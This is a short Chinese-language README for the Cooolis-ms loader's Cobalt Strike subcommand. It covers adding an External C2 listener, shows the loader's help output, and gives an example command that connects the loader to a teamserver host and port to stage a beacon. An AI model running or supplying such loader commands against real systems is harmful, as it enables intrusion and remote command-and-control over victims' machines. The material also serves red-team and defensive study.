如果你要使用cobalstrike子命令，需要在Cobalt Strike上添加一个External C2的监听器。

## 基本说明

Cobalt Strike的`External C2`提供了一个完整的流程来为其他程序实现不同协议之间的转换通信，达到兼容不同苛刻的网络环境，使得C2正常运行。

## 添加监听器

点击`Cobalt Strike -> Listeners`, 按下`Add`, 选择 `External C2`来添加。

![](https://cobaltstrike.com/images/40externalc2.png)

注意：如果非本机测试使用，不要勾选`Bind to localhost only`。

## 使用方法

```
[~\Documents\Cooolis-ms\Cooolis-ms-Loader\Release]> .\Cooolis-ms.exe cobaltstrike -h
Cobalt Strike External C2 Loader
Usage: C:\Users\Administrator\Documents\Cooolis-ms\Cooolis-ms-Loader\Release\Cooolis-ms.exe cobaltstrike [OPTIONS]

Options:
  -h,--help                   Print this help message and exit
  -P,--PORT UINT:INT in [1 - 65535] REQUIRED
                              External C2 Port
  -H,--HOST TEXT:IPV4 REQUIRED
                              External C2 Host
```

一共两个参数，分别代表Teamserver的IP地址，以及External C2的端口。

命令示例：

```
Cooolis-ms.exe cobaltstrike -H 10.1.1.1 -P 2222
```

### 想了解更多

参考文档：[External C2 Specification](https://cobaltstrike.com/help-externalc2)

## 关于其他

如果你觉得这个项目不错，请给我一个Star～


## issue

[我要提交建议或问题](https://github.com/Rvn0xsy/Cooolis-ms/issues)

## LICENSE

[GNU General Public License v3.0](https://github.com/Rvn0xsy/Cooolis-ms/blob/master/LICENSE)
